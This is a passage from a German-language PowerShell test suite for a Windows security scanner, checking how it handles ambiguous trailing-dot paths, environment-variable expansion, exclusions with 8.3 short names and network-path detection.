            $liste = ($reste | ForEach-Object { '"' + $ordner + '\' + $_ + '"' }) -join ' '
            $lauf = Invoke-WaechterTestProzess -Programm (Join-Path ([Environment]::SystemDirectory) 'cmd.exe') -Befehlszeile ('/d /s /c "for %I in (' + $liste + ') do @echo [%~fI]"') -ZeitlimitSek 60
            $zeilen = @(([string]$lauf.Stdout).Split([char[]]@([char]13, [char]10), [System.StringSplitOptions]::RemoveEmptyEntries))
            Assert-WaechterGleich $reste.Count $zeilen.Count ('eine Zeile je Fall: ' + ($zeilen -join ' / '))
            for ($i = 0; $i -lt $reste.Count; $i++) {
                $w32 = $zeilen[$i]
                Assert-WaechterWahr ($w32.StartsWith('[', $o) -and $w32.EndsWith(']', $o)) ('Ausgabe: ' + $w32)
                $w32 = $w32.Substring(1, $w32.Length - 2)
                $teile = [System.Collections.Generic.List[string]]::new()
                foreach ($s in $reste[$i].TrimEnd([char]32).Split([char]'\')) {
                    if ($s.Length -eq 0 -or [string]::Equals($s, '.', $o)) { continue }
                    if ([string]::Equals($s, '..', $o)) { if ($teile.Count -gt 0) { $teile.RemoveAt($teile.Count - 1) }; continue }
                    $teile.Add($s)
                }
                $naiv = $ordner + '\' + ($teile.ToArray() -join '\')
                $z = Split-WaechterLokalPfad ($ordner + '\' + $reste[$i]) -MitGrund
                $aendert = -not [string]::Equals($w32, $naiv, $o)
                $mitRand = $false
                foreach ($s in $reste[$i].TrimEnd([char]32).Split([char]'\')) {
                    if ($s.Length -eq 0 -or [string]::Equals($s, '.', $o) -or [string]::Equals($s, '..', $o)) { continue }
                    if ($s.EndsWith('.', $o) -or $s.EndsWith(' ', $o)) { $mitRand = $true }
                }
                $fall = '[' + $reste[$i] + '] -> [' + $w32.Substring($ordner.Length) + ']'
                if ($aendert) { Assert-WaechterWahr ($null -ne $z.Mehrdeutig) ('Windows aendert, also mehrdeutig: ' + $fall) }
                Assert-WaechterGleich $mitRand ($null -ne $z.Mehrdeutig) ('mehrdeutig genau dann, wenn ein Bestandteil auf Punkt/Leerzeichen endet: ' + $fall)
                if ($null -eq $z.Mehrdeutig) { Assert-WaechterGleichExakt $w32 $z.Pfad ('Pfad wie Windows: [' + $reste[$i] + ']') }
            }
        }

        [void][System.IO.Directory]::CreateDirectory($x + '\src')
        [System.IO.File]::WriteAllText($x + '\src\f.ps1', 'Write-Output test')
        [void][System.IO.Directory]::CreateDirectory($x + '\src.')
        [System.IO.File]::WriteAllText($x + '\src.\g.ps1', 'Write-Output test')
        [void][System.IO.Directory]::CreateDirectory($x + '\lib' + $nb)
        [System.IO.File]::WriteAllText($x + '\lib' + $nb + '\h.ps1', 'Write-Output test')
        $erg = Get-WaechterDateien -Wurzeln @($ordner)
        $gefunden = [System.Collections.Generic.List[string]]::new()
        foreach ($f in $erg.Dateien) { $gefunden.Add($f.FullName) }
        Assert-WaechterGleich 3 $gefunden.Count ('geliefert: ' + (ConvertTo-WaechterAnzeigeText ($gefunden.ToArray() -join ' | ')))
        foreach ($p in @(($ordner + '\src\f.ps1'), $t, $upd)) { Assert-WaechterEnthaelt $gefunden $p 'eindeutige Dateien geliefert' }
        $erwartet = @{}
        foreach ($n in $dateiNamen) { $erwartet[$ordner + '\' + $n] = $false }
        $erwartet[$ordner + '\src.'] = $true
        $erwartet[$ordner + '\lib' + $nb] = $true
        Assert-WaechterGleich $erwartet.Count $erg.Mehrdeutig.Count 'Anzahl Mehrdeutig'
        Assert-WaechterGleich $erwartet.Count $erg.NichtEindeutig.Count 'Anzahl NichtEindeutig (wie bisher, Pfade)'
        foreach ($m in $erg.Mehrdeutig) {
            $name = 'Eintrag [' + (ConvertTo-WaechterAnzeigeText $m.Name) + ']'
            Assert-WaechterWahr ($erwartet.ContainsKey($m.Pfad)) ($name + ': erwarteter Pfad')
            Assert-WaechterGleichExakt $ordner ($m.Pfad.Substring(0, $m.Pfad.LastIndexOf([char]'\'))) ($name + ': Rohpfad aus der Aufzaehlung')
            Assert-WaechterGleichExakt ($m.Pfad.Substring($ordner.Length + 1)) $m.Name ($name + ': Name')
            Assert-WaechterGleichExakt ('\\?\' + $m.Pfad) $m.ExaktPfad ($name + ': ExaktPfad')
            Assert-WaechterGleich $erwartet[$m.Pfad] $m.IstOrdner ($name + ': IstOrdner')
            Assert-WaechterWahr ($m.Attribute -is [int]) ($name + ': Attribute als int')
            Assert-WaechterGleich ([int][System.IO.File]::GetAttributes($m.ExaktPfad)) $m.Attribute ($name + ': Attribute wie die Datei (aus der Aufzaehlung)')
            Assert-WaechterGleich $m.IstOrdner ((([int]$m.Attribute) -band 0x10) -ne 0) ($name + ': Ordner-Bit passt zu IstOrdner')
            Assert-WaechterGleich $false $m.IstLink ($name + ': IstLink (kein Reparse-Punkt)')
            Assert-WaechterGleichExakt 'Mehrdeutig' $m.Art ($name + ': Art')
            Assert-WaechterWahr (-not $m.Ok -and -not $m.Pruefbar -and -not $m.IstNetzwerk -and $m.NichtGeprueft -and $m.Existiert) ($name + ': Status')
            Assert-WaechterWahr ($m.Grund.StartsWith($script:WaechterNichtPruefbarGrund, $o) -and $m.Grund.IndexOf('U+', $o) -ge 0) ($name + ': Grund mit U+XXXX')
            Assert-WaechterWahr ($m.Grund.IndexOfAny($script:WaechterNetEndZeichen) -lt 0) ($name + ': Zeichen nie roh im Grund')
            Assert-WaechterGleichExakt $m.Grund (Get-WaechterSperrGrund $m) ($name + ': passt zu Get-WaechterSperrGrund')
            Assert-WaechterEnthaelt $erg.NichtEindeutig $m.Pfad ($name + ': auch in NichtEindeutig')
            Assert-WaechterGleichExakt 'NichtGeprueft' (Get-WaechterSignatur -Pfad $m.ExaktPfad).Status ($name + ': auch ExaktPfad wird nicht geprueft')
        }
        Assert-WaechterGleichExakt (Get-WaechterMehrdeutigText 'endet auf U+002E (Punkt)') (@($erg.Mehrdeutig | Where-Object { [string]::Equals($_.Name, 'src.', $o) })[0]).Grund 'Grund fuer src.'
        $zaehler = @{ Attribute = 0; Link = 0 }
        & {
            function Get-WaechterPfadAttribute { param([string]$Pfad) $zaehler.Attribute++; return $null }
            function Get-WaechterLinkDaten { param([string]$Pfad) $zaehler.Link++; return $null }
            foreach ($fall in @(@{ A = 0x410; Link = $true; Online = $false }, @{ A = (0x20 -bor 0x400 -bor 0x400000); Link = $true; Online = $true },
                    @{ A = 0x40020; Link = $false; Online = $true }, @{ A = 0x1020; Link = $false; Online = $false }, @{ A = 0x20; Link = $false; Online = $false })) {
                $me = New-WaechterMehrdeutigEintrag -Pfad 'C:\WaechterTest\gibt-es-nicht\lnk.' -Name 'lnk.' -IstOrdner $true -Attribute $fall.A
                $name = 'Eintrag mit Attributen 0x' + ('{0:X}' -f [int]$fall.A)
                Assert-WaechterGleich ([int]$fall.A) $me.Attribute ($name + ': Attribute')
                Assert-WaechterGleich $fall.Link $me.IstLink ($name + ': IstLink')
                Assert-WaechterGleich $fall.Online $me.NurOnline ($name + ': NurOnline')
            }
        }
        Assert-WaechterGleich 0 ($zaehler.Attribute + $zaehler.Link) 'New-WaechterMehrdeutigEintrag: kein Zugriff'
        $wurzel = Get-WaechterDateien -Wurzeln @($ordner + '\src.')
        Assert-WaechterGleich 0 $wurzel.Dateien.Count 'mehrdeutige Wurzel: nicht durchsucht'
        Assert-WaechterGleichExakt 'Mehrdeutig' (@($wurzel.UebersprungeneWurzeln)[0]).Art 'mehrdeutige Wurzel: uebersprungen mit Art'
    } finally {
        foreach ($s in $sperren) { $s.Dispose() }
        if ([System.IO.Directory]::Exists($x)) {
            $stapel = [System.Collections.Generic.Stack[string]]::new()
            $reihe = [System.Collections.Generic.List[string]]::new()
            $stapel.Push($x)
            while ($stapel.Count -gt 0) {
                $d = $stapel.Pop()
                $reihe.Add($d)
                if (([int][System.IO.File]::GetAttributes($d) -band [int][System.IO.FileAttributes]::ReparsePoint) -ne 0) { continue }
                foreach ($datei in [System.IO.Directory]::GetFiles($d)) { [System.IO.File]::SetAttributes($datei, [System.IO.FileAttributes]::Normal); [System.IO.File]::Delete($datei) }
                foreach ($u in [System.IO.Directory]::GetDirectories($d)) { $stapel.Push($u) }
            }
            for ($i = $reihe.Count - 1; $i -ge 1; $i--) { [System.IO.Directory]::Delete($reihe[$i], $false) }
        }
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Datenordner: Umgebungsvariablen werden nicht noch einmal ersetzt' -Skript {
    $vorher = Get-WaechterPfad -Art Daten
    $ordner = New-WaechterTestOrdner 'einmal'
    try {
        $env:WAECHTER_TEST_DATA = 'C:\WaechterTest\anderer-Ordner'
        $roh = Join-Path $ordner '%WAECHTER_TEST_DATA%\daten'
        Set-WaechterDatenOrdner -Pfad $roh
        Assert-WaechterGleichExakt $roh (Get-WaechterPfad -Art Daten) 'Datenordner bleibt Text mit Prozentzeichen'
        Set-WaechterDatenOrdner -Pfad ($ordner + '\a\..\daten\')
        Assert-WaechterGleichExakt ($ordner + '\daten') (Get-WaechterPfad -Art Daten) 'sonst normalisiert wie bisher'
        Assert-WaechterGleichExakt '%WAECHTER_TEST_DATA%\x' (ConvertTo-WaechterNormPfad '%WAECHTER_TEST_DATA%\x') 'ohne -OhneUmgebung: Text bleibt'
        Assert-WaechterGleichExakt '%WAECHTER_TEST_DATA%\x' (ConvertTo-WaechterNormPfad '%WAECHTER_TEST_DATA%\x' -OhneUmgebung) '-OhneUmgebung: Text bleibt'
    } finally {
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_DATA', $null, [System.EnvironmentVariableTarget]::Process)
        if ([string]::IsNullOrEmpty($vorher)) { $vorher = Get-WaechterPfad -Art Basis }
        Set-WaechterDatenOrdner -Pfad $vorher
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Ausschluesse: Set-/Update- ersetzen nie noch einmal, auch nicht im langen Namen eines 8.3-Kurznamens' -Skript {
    $ordner = New-WaechterTestOrdner 'ausschluss-einmal'
    $prozess = [System.EnvironmentVariableTarget]::Process
    $variable = 'WAECHTERTEST_AUS_EINMAL'
    $vorher = Get-WaechterPfad -Art Daten
    try {
        if ($ordner.IndexOf([char]'%') -ge 0 -or $ordner.IndexOf([char]'~') -ge 0) { Skip-WaechterTest ('Testordner enthaelt selbst % oder ~: ' + $ordner) }
        $lang = $ordner + '\langername-%' + $variable + '%'
        $anders = $ordner + '\langername-anders'
        [void][System.IO.Directory]::CreateDirectory($lang)
        [void][System.IO.Directory]::CreateDirectory($anders)
        [Environment]::SetEnvironmentVariable($variable, 'anders', $prozess)
        $pruefe = {
            param([string]$Wie)
            $aktiv = @(Get-WaechterStandardAusschluesse)
            $hatLang = $false; $hatAnders = $false
            foreach ($a in $aktiv) {
                if ([string]::Equals($a, $lang, [System.StringComparison]::Ordinal)) { $hatLang = $true }
                if ([string]::Equals($a, $anders, [System.StringComparison]::OrdinalIgnoreCase)) { $hatAnders = $true }
            }
            Assert-WaechterWahr $hatLang ($Wie + ': Ordner mit % im Namen ausgeschlossen (aktiv: ' + ($aktiv -join ' / ') + ')')
            Assert-WaechterFalsch $hatAnders ($Wie + ': der andere Ordner ist nicht ausgeschlossen')
        }
        Assert-WaechterGleichExakt $lang (@(Set-WaechterAusschluesse -Pfade @($lang)) -join '|') 'Set-: Text bleibt'
        & $pruefe 'Set-'
        Update-WaechterAusschluesse
        & $pruefe 'Update- noch einmal'
        $kurzName = $null
        try { $kurzName = [string](New-Object -ComObject Scripting.FileSystemObject).GetFolder($lang).ShortName } catch { $kurzName = $null }
        if (-not [string]::IsNullOrEmpty($kurzName) -and $kurzName.IndexOf([char]'~') -ge 0 -and $kurzName.IndexOf([char]'%') -lt 0) {
            $kurz = $ordner + '\' + $kurzName
            Assert-WaechterGleichExakt $lang (@(Set-WaechterAusschluesse -Pfade @($kurz)) -join '|') 'Kurzname: Set- liefert den langen Namen, nicht ersetzt'
            & $pruefe 'Kurzname, Set-'
            Update-WaechterAusschluesse
            & $pruefe 'Kurzname, Update- noch einmal'
            $k = New-WaechterKontext -Modus Scan -KeineFragen -DatenOrdner (Join-Path (Get-WaechterPfad -Art Fixtures) 'nicht-angelegt') -Ausschluesse @($kurz)
            Assert-WaechterEnthaelt $k.Ausschlusspfade $lang 'Kontext.Ausschlusspfade: langer Name'
            & $pruefe 'Kurzname, New-WaechterKontext'
        }
        Assert-WaechterGleich 0 @(Set-WaechterAusschluesse -Pfade @('%' + $variable + '%\x')).Count 'nicht ersetzt, kein absoluter Pfad'
    } finally {
        [void](Set-WaechterAusschluesse -Pfade @())
        [Environment]::SetEnvironmentVariable($variable, $null, $prozess)
        if ([string]::IsNullOrEmpty($vorher)) { $vorher = Get-WaechterPfad -Art Basis }
        Set-WaechterDatenOrdner -Pfad $vorher
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Expand-WaechterUmgebung: genau eine Ersetzung, verschachtelt erkannt' -Skript {
    $namen = @('WAECHTER_TEST_E1', 'WAECHTER_TEST_E2', 'WAECHTER_TEST_E3')
    $p = [System.EnvironmentVariableTarget]::Process
    try {
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_E1', '%WAECHTER_TEST_E2%', $p)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_E2', '%WAECHTER_TEST_E3%', $p)
        [Environment]::SetEnvironmentVariable('WAECHTER_TEST_E3', 'ende', $p)
        $r = Expand-WaechterUmgebung -Text 'C:\x\%WAECHTER_TEST_E1%\a.exe'
        Assert-WaechterGleichExakt 'C:\x\%WAECHTER_TEST_E2%\a.exe' $r.Text 'genau eine Ersetzung (wie Windows)'
        Assert-WaechterWahr $r.Verschachtelt 'verschachtelte Variable erkannt'
        Assert-WaechterWahr $r.Geaendert 'geaendert'
        $r2 = Expand-WaechterUmgebung -Text 'C:\x\%WAECHTER_TEST_E3%\a.exe'
        Assert-WaechterGleichExakt 'C:\x\ende\a.exe' $r2.Text 'einfache Variable'
        Assert-WaechterFalsch $r2.Verschachtelt 'einfache Variable: nicht verschachtelt'
        Assert-WaechterWahr $r2.Geaendert 'einfache Variable: geaendert'
        $r3 = Expand-WaechterUmgebung -Text 'C:\x\%WAECHTER_TEST_NICHT_DA%\a.exe'
        Assert-WaechterGleichExakt 'C:\x\%WAECHTER_TEST_NICHT_DA%\a.exe' $r3.Text 'unbekannte Variable bleibt Text'
        Assert-WaechterFalsch ($r3.Verschachtelt -or $r3.Geaendert) 'unbekannte Variable: weder verschachtelt noch geaendert'
        $r4 = Expand-WaechterUmgebung -Text 'C:\x\a.exe'
        Assert-WaechterGleichExakt 'C:\x\a.exe' $r4.Text 'ohne Prozentzeichen unveraendert'
        Assert-WaechterFalsch ($r4.Verschachtelt -or $r4.Geaendert) 'ohne Prozentzeichen: nichts'
        Assert-WaechterGleich $null (Expand-WaechterUmgebung -Text $null).Text '$null bleibt $null'
        Assert-WaechterGleichExakt '' (Expand-WaechterUmgebung -Text '').Text 'leer bleibt leer'
        $r5 = Expand-WaechterUmgebung -Text $r.Text
        Assert-WaechterGleichExakt 'C:\x\%WAECHTER_TEST_E3%\a.exe' $r5.Text 'zweiter Aufruf ersetzt erneut (darum nie zweimal aufrufen)'
    } finally { foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, $null, $p) } }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Expand-WaechterUmgebungText ersetzt nach den Regeln von Windows (gleich ExpandEnvironmentVariables), cmd-Formen bleiben Text' -Skript {
    $p = [System.EnvironmentVariableTarget]::Process
    $werte = [ordered]@{ 'WAECHTERTEST_LA' = 'C:\Werk\a'; 'WAECHTERTEST_LB' = '%WAECHTERTEST_LA%'; 'WAECHTERTEST_LC' = 'x%y' }
    $tabelle = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    foreach ($n in $werte.Keys) { $tabelle[$n] = $werte[$n] }
    $faelle = @('%WAECHTERTEST_LA%\b.exe', '%waechtertest_la%', '%%WAECHTERTEST_LA%', '%WAECHTERTEST_NICHT_DA%WAECHTERTEST_LA%', 'x%WAECHTERTEST_LA',
        '%WAECHTERTEST_LA%%WAECHTERTEST_LC%', '%WAECHTERTEST_LC%WAECHTERTEST_LA%', '%WAECHTERTEST_LB%', '%WAECHTERTEST_LA:~0,2%', '%WAECHTERTEST_LA:a=b%',
        '!WAECHTERTEST_LA!', '%WAECHTERTEST LA%', '%', '%%', '%%%', 'ohne', '')
    try {
        foreach ($n in $werte.Keys) { [Environment]::SetEnvironmentVariable($n, $werte[$n], $p) }
        foreach ($f in $faelle) {
            Assert-WaechterGleichExakt ([Environment]::ExpandEnvironmentVariables($f)) (Expand-WaechterUmgebungText -Text $f -Tabelle $tabelle) ('wie Windows: ' + $f)
        }
    } finally { foreach ($n in $werte.Keys) { [Environment]::SetEnvironmentVariable($n, [NullString]::Value, $p) } }
    Assert-WaechterGleichExakt 'C:\Werk\a\b.exe' (Expand-WaechterUmgebungText -Text '%WAECHTERTEST_LA%\b.exe' -Tabelle $tabelle) 'bekannte Variable'
    Assert-WaechterGleichExakt '%WAECHTERTEST_LA%' (Expand-WaechterUmgebungText -Text '%WAECHTERTEST_LB%' -Tabelle $tabelle) 'genau eine Ersetzung'
    Assert-WaechterGleichExakt '%WAECHTERTEST_NICHT_DAC:\Werk\a' (Expand-WaechterUmgebungText -Text '%WAECHTERTEST_NICHT_DA%WAECHTERTEST_LA%' -Tabelle $tabelle) 'unbekannt: weiter ab dem schliessenden %'
    foreach ($f in @('%WAECHTERTEST_LA:~0,2%', '%WAECHTERTEST_LA:a=b%', '!WAECHTERTEST_LA!')) {
        Assert-WaechterGleichExakt $f (Expand-WaechterUmgebungText -Text $f -Tabelle $tabelle) ('cmd-Form bleibt Text: ' + $f)
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Expand-WaechterUmgebung -Cmd/-Verzoegert ersetzt Teilstuecke und Ersetzungen wie cmd.exe, genau einmal; ohne Schalter bleiben sie Text' -Skript {
    $p = [System.EnvironmentVariableTarget]::Process
    $namen = @('WAECHTERTEST_5A', 'WAECHTERTEST_5B')
    $faelle = @(
        @('%WAECHTERTEST_5A:~1,2%', 'bc', 'bc'),
        @('%WAECHTERTEST_5A:~-3%', 'hij', 'hij'),
        @('%WAECHTERTEST_5A:~2,-3%', 'cdefg', 'cdefg'),
        @('%WAECHTERTEST_5A:~20%', '', ''),
        @('%WAECHTERTEST_5A:~-20,2%', 'ab', 'ab'),
        @('%WAECHTERTEST_5A:~3,0%', '', ''),
        @('%waechtertest_5a:CDE=x%', 'abxfghij', 'abxfghij'),
        @('%WAECHTERTEST_5A:*d=Q%', 'Qefghij', 'Qefghij'),
        @('%WAECHTERTEST_5A:*zz=Q%', 'abcdefghij', 'abcdefghij'),
        @('%WAECHTERTEST_5A:=x%', '%WAECHTERTEST_5A:=x%', '%WAECHTERTEST_5A:=x%'),
        @('%WAECHTERTEST_5A:~1,x%', '%WAECHTERTEST_5A:~1,x%', '%WAECHTERTEST_5A:~1,x%'),
        @('%WAECHTERTEST_NICHT_DA:~1%', '%WAECHTERTEST_NICHT_DA:~1%', '%WAECHTERTEST_NICHT_DA:~1%'),
        @('!WAECHTERTEST_5A:~1,2!', '!WAECHTERTEST_5A:~1,2!', 'bc'),
        @('!WAECHTERTEST_5A!', '!WAECHTERTEST_5A!', 'abcdefghij'),
        @('x %WAECHTERTEST_5A:~0,1%!WAECHTERTEST_5A:~-1! y', 'x a!WAECHTERTEST_5A:~-1! y', 'x aj y')
    )
    try {
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_5A', 'abcdefghij', $p)
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_5B', '%WAECHTERTEST_5A:~1,2%', $p)
        foreach ($f in $faelle) {
            $roh = Expand-WaechterUmgebung -Text $f[0]
            Assert-WaechterGleichExakt $f[0] $roh.Text ('ohne Schalter bleibt die cmd-Form Text: ' + $f[0])
            Assert-WaechterFalsch $roh.Geaendert ('ohne Schalter nicht geaendert: ' + $f[0])
            Assert-WaechterGleichExakt $f[1] (Expand-WaechterUmgebung -Text $f[0] -Cmd).Text ('-Cmd: ' + $f[0])
            Assert-WaechterGleichExakt $f[2] (Expand-WaechterUmgebung -Text $f[0] -Verzoegert).Text ('-Verzoegert: ' + $f[0])
        }
        $e = Expand-WaechterUmgebung -Text 'C:\%WAECHTERTEST_5A:~1,2%\a.exe' -Cmd
        Assert-WaechterGleichExakt 'C:\bc\a.exe' $e.Text '-Cmd im Pfad'
        Assert-WaechterWahr ($e.Geaendert -and -not $e.Verschachtelt) '-Cmd: geaendert, nicht verschachtelt'
        $e = Expand-WaechterUmgebung -Text '%WAECHTERTEST_5B%' -Cmd
        Assert-WaechterGleichExakt '%WAECHTERTEST_5A:~1,2%' $e.Text 'genau eine Ersetzung'
        Assert-WaechterWahr $e.Verschachtelt 'verschachtelt erkannt'
        $t = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
        $t['WAECHTERTEST_5A'] = '0123456789'
        $stand = [pscustomobject]@{ Werte = $t; Fehler = [string[]]@() }
        & {
            function Get-WaechterSystemUmgebungStand { return $stand }
            $l = Get-WaechterUmgebungLesarten -Text '%WAECHTERTEST_5A:~1,2%' -Cmd
            Assert-WaechterGleich 2 $l.Count 'Lesarten mit -Cmd'
            Assert-WaechterGleichExakt '12' ([string]$l[0].Text) 'Systemkonto mit -Cmd'
            Assert-WaechterGleichExakt 'bc' ([string]$l[1].Text) 'Prozess mit -Cmd'
            $l = Get-WaechterUmgebungLesarten -Text '!WAECHTERTEST_5A:~-2!' -Verzoegert
            Assert-WaechterGleich 2 $l.Count 'Lesarten mit -Verzoegert'
            Assert-WaechterGleichExakt '89' ([string]$l[0].Text) 'Systemkonto mit -Verzoegert'
            Assert-WaechterGleichExakt 'ij' ([string]$l[1].Text) 'Prozess mit -Verzoegert'
            $l = Get-WaechterUmgebungLesarten -Text '%WAECHTERTEST_5A:~1,2%'
            Assert-WaechterGleich 1 $l.Count 'ohne Schalter: eine Lesart (Text)'
            Assert-WaechterGleichExakt '%WAECHTERTEST_5A:~1,2%' ([string]$l[0].Text) 'ohne Schalter bleibt der Text'
        }
    } finally { foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, [NullString]::Value, $p) } }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Lesart Systemkonto, beide Lesarten (Get-WaechterUmgebungLesarten) und Netzwerkpruefung in beiden (Stub-Tabelle)' -Skript {
    $p = [System.EnvironmentVariableTarget]::Process
    $namen = @('WAECHTERTEST_PROZ', 'WAECHTERTEST_GLEICH', 'WAECHTERTEST_VV', 'WAECHTERTEST_NETZ')
    $t = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $t['WAECHTERTEST_SYS'] = 'C:\System'
    $t['WAECHTERTEST_GLEICH'] = 'C:\Gleich'
    $t['WAECHTERTEST_VV'] = '%WAECHTERTEST_PROZ%'
    $t['WAECHTERTEST_V1'] = '%WAECHTERTEST_SYS%'
    $t['WAECHTERTEST_SYSNETZ'] = '//203.0.113.5/s'
    $stand = [pscustomobject]@{ Werte = $t; Fehler = [string[]]@() }
    try {
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_PROZ', 'C:\Prozess', $p)
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_GLEICH', 'C:\Gleich', $p)
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_VV', '%WAECHTERTEST_PROZ%', $p)
        [Environment]::SetEnvironmentVariable('WAECHTERTEST_NETZ', '\\server.example.invalid\freigabe', $p)
        & {
            function Get-WaechterSystemUmgebungStand { return $stand }
            $r = Expand-WaechterUmgebung -Text '%WAECHTERTEST_SYS%\a.exe' -Systemkonto
            Assert-WaechterGleichExakt 'C:\System\a.exe' $r.Text 'Systemkonto: Wert aus der Tabelle'
            Assert-WaechterGleichExakt 'Systemkonto' $r.Lesart 'Lesart'
            Assert-WaechterWahr ($r.Geaendert -and -not $r.Verschachtelt) 'geaendert, nicht verschachtelt'
            $r = Expand-WaechterUmgebung -Text '%WAECHTERTEST_PROZ%\a.exe' -Systemkonto
            Assert-WaechterGleichExakt '%WAECHTERTEST_PROZ%\a.exe' $r.Text 'dem Systemkonto unbekannt: bleibt Text (nie aus der Prozessumgebung)'
            Assert-WaechterFalsch $r.Geaendert 'unbekannt: nicht geaendert'
            $r = Expand-WaechterUmgebung -Text '%WAECHTERTEST_V1%' -Systemkonto
            Assert-WaechterGleichExakt '%WAECHTERTEST_SYS%' $r.Text 'Systemkonto: genau eine Ersetzung'
            Assert-WaechterWahr $r.Verschachtelt 'Systemkonto: verschachtelt (zweite Ersetzung mit derselben Tabelle)'
            Assert-WaechterGleichExakt 'Prozess' (Expand-WaechterUmgebung -Text '%WAECHTERTEST_PROZ%').Lesart 'ohne Schalter: Lesart Prozess'
            $l = Get-WaechterUmgebungLesarten -Text '%WAECHTERTEST_PROZ%\a.exe'
            Assert-WaechterGleich 2 $l.Count 'zwei Lesarten'
            Assert-WaechterGleichExakt 'Systemkonto' $l[0].Lesart 'zuerst Systemkonto'
            Assert-WaechterGleichExakt '%WAECHTERTEST_PROZ%\a.exe' $l[0].Text 'Systemkonto: woertlich'
            Assert-WaechterGleichExakt 'Prozess' $l[1].Lesart 'dann Prozess'
            Assert-WaechterGleichExakt 'C:\Prozess\a.exe' $l[1].Text 'Prozess: ersetzt'
            $l = Get-WaechterUmgebungLesarten -Text '%WAECHTERTEST_GLEICH%\a.exe'
            Assert-WaechterGleich 1 $l.Count 'gleicher Text nur einmal'
            Assert-WaechterGleichExakt 'C:\Gleich\a.exe' $l[0].Text 'gleicher Text'
            $l = Get-WaechterUmgebungLesarten -Text '%WAECHTERTEST_VV%'
            Assert-WaechterGleich 1 $l.Count 'gleicher Text, Verschachtelt aus beiden'
            Assert-WaechterWahr $l[0].Verschachtelt 'Verschachtelt aus der Prozess-Lesart uebernommen'
            $l = Get-WaechterUmgebungLesarten -Text 'C:\x\a.exe'
            Assert-WaechterGleich 1 $l.Count 'ohne Variable: eine Lesart'
            Assert-WaechterFalsch $l[0].Geaendert 'ohne Variable: unveraendert'
            $l = Get-WaechterUmgebungLesarten -Text $null
            Assert-WaechterGleich 1 $l.Count '$null: eine Lesart'
            Assert-WaechterGleich $null $l[0].Text '$null bleibt $null'
            Assert-WaechterWahr (Test-WaechterNetzwerkPfad '%WAECHTERTEST_NETZ%\x.exe') 'Netzwerk in der Prozess-Lesart'
            Assert-WaechterWahr (Test-WaechterNetzwerkPfad '%WAECHTERTEST_SYSNETZ%\x.exe') 'Netzwerk in der Systemkonto-Lesart'
            Assert-WaechterFalsch (Test-WaechterNetzwerkPfad '%WAECHTERTEST_SYS%\x.exe') 'lokal in beiden Lesarten'
        }
    } finally { foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, [NullString]::Value, $p) } }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Gemeinsame Ordner aus ProfileList (Get-WaechterGemeinsamerOrdner), Admin-Datenordner nur als lokaler Laufwerkspfad (Stubs)' -Skript {
    $t = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $t['SystemDrive'] = 'C:'
    $stand = [pscustomobject]@{ Werte = $t; Fehler = [string[]]@() }
    $nb = [string][char]0xA0
    & {
        function Get-WaechterSystemUmgebungStand { return $stand }
        function Get-WaechterRegistryWerte { param([string]$Pfad) return $werteStub }
        $faelle = @(
            @('ExpandString', '%SystemDrive%\ProgramData', 'C:\ProgramData'),
            @('String', 'D:\Daten', 'D:\Daten'),
            @('ExpandString', '%WAECHTERTEST_NICHT_DA%\x', $null),
            @('ExpandString', '', $null),
            @('String', '', $null),
            @('DWord', '1', $null),
            @('MultiString', 'C:\x', $null),
            @('String', ('C:\Daten' + $nb), ('C:\Daten' + $nb))
        )
        foreach ($f in $faelle) {
            $werteStub = @([pscustomobject]@{ Name = 'ProgramData'; Art = $f[0]; Wert = $f[1] })
            Assert-WaechterGleichExakt $f[2] (Get-WaechterGemeinsamerOrdner -Art ProgramData) ('ProfileList ' + $f[0] + ': ' + $f[1])
        }
        $werteStub = @([pscustomobject]@{ Name = 'public'; Art = 'ExpandString'; Wert = '%SystemDrive%\Users\Public' })
        Assert-WaechterGleich $null (Get-WaechterGemeinsamerOrdner -Art ProgramData) 'Wert fehlt: $null'
        Assert-WaechterGleichExakt 'C:\Users\Public' (Get-WaechterGemeinsamerOrdner -Art Public) 'Public (Name ohne Gross-/Kleinschreibung)'
    }
    & {
        function Get-WaechterGemeinsamerOrdner { param([string]$Art) return $gemeinsam }
        $gemeinsam = 'C:\WaechterStub\PD'
        Assert-WaechterGleichExakt 'C:\WaechterStub\PD\ONIDEV\Shield' (Get-WaechterStandardDatenOrdner -Admin) 'Admin: ProgramData aus ProfileList'
        foreach ($g in @($null, '', 'ProgramData', '\\server.example.invalid\pd', '\\?\C:\WaechterStub\PD')) {
            $gemeinsam = $g
            Assert-WaechterGleich $null (Get-WaechterStandardDatenOrdner -Admin) ('Admin: kein lokaler Laufwerkspfad: ' + $g)
        }
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Shell-Ordner je Benutzer und gemeinsam aus User Shell Folders, Rueckfall Shell Folders, Umgebung nur aus der Tabelle (Stubs)' -Skript {
    $tb = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $tb['USERPROFILE'] = 'C:\Users\Stub'
    $ts = [System.Collections.Generic.Dictionary[string,string]]::new([System.StringComparer]::OrdinalIgnoreCase)
    $ts['ProgramData'] = 'C:\StubPD'; $ts['PUBLIC'] = 'C:\StubPublic'
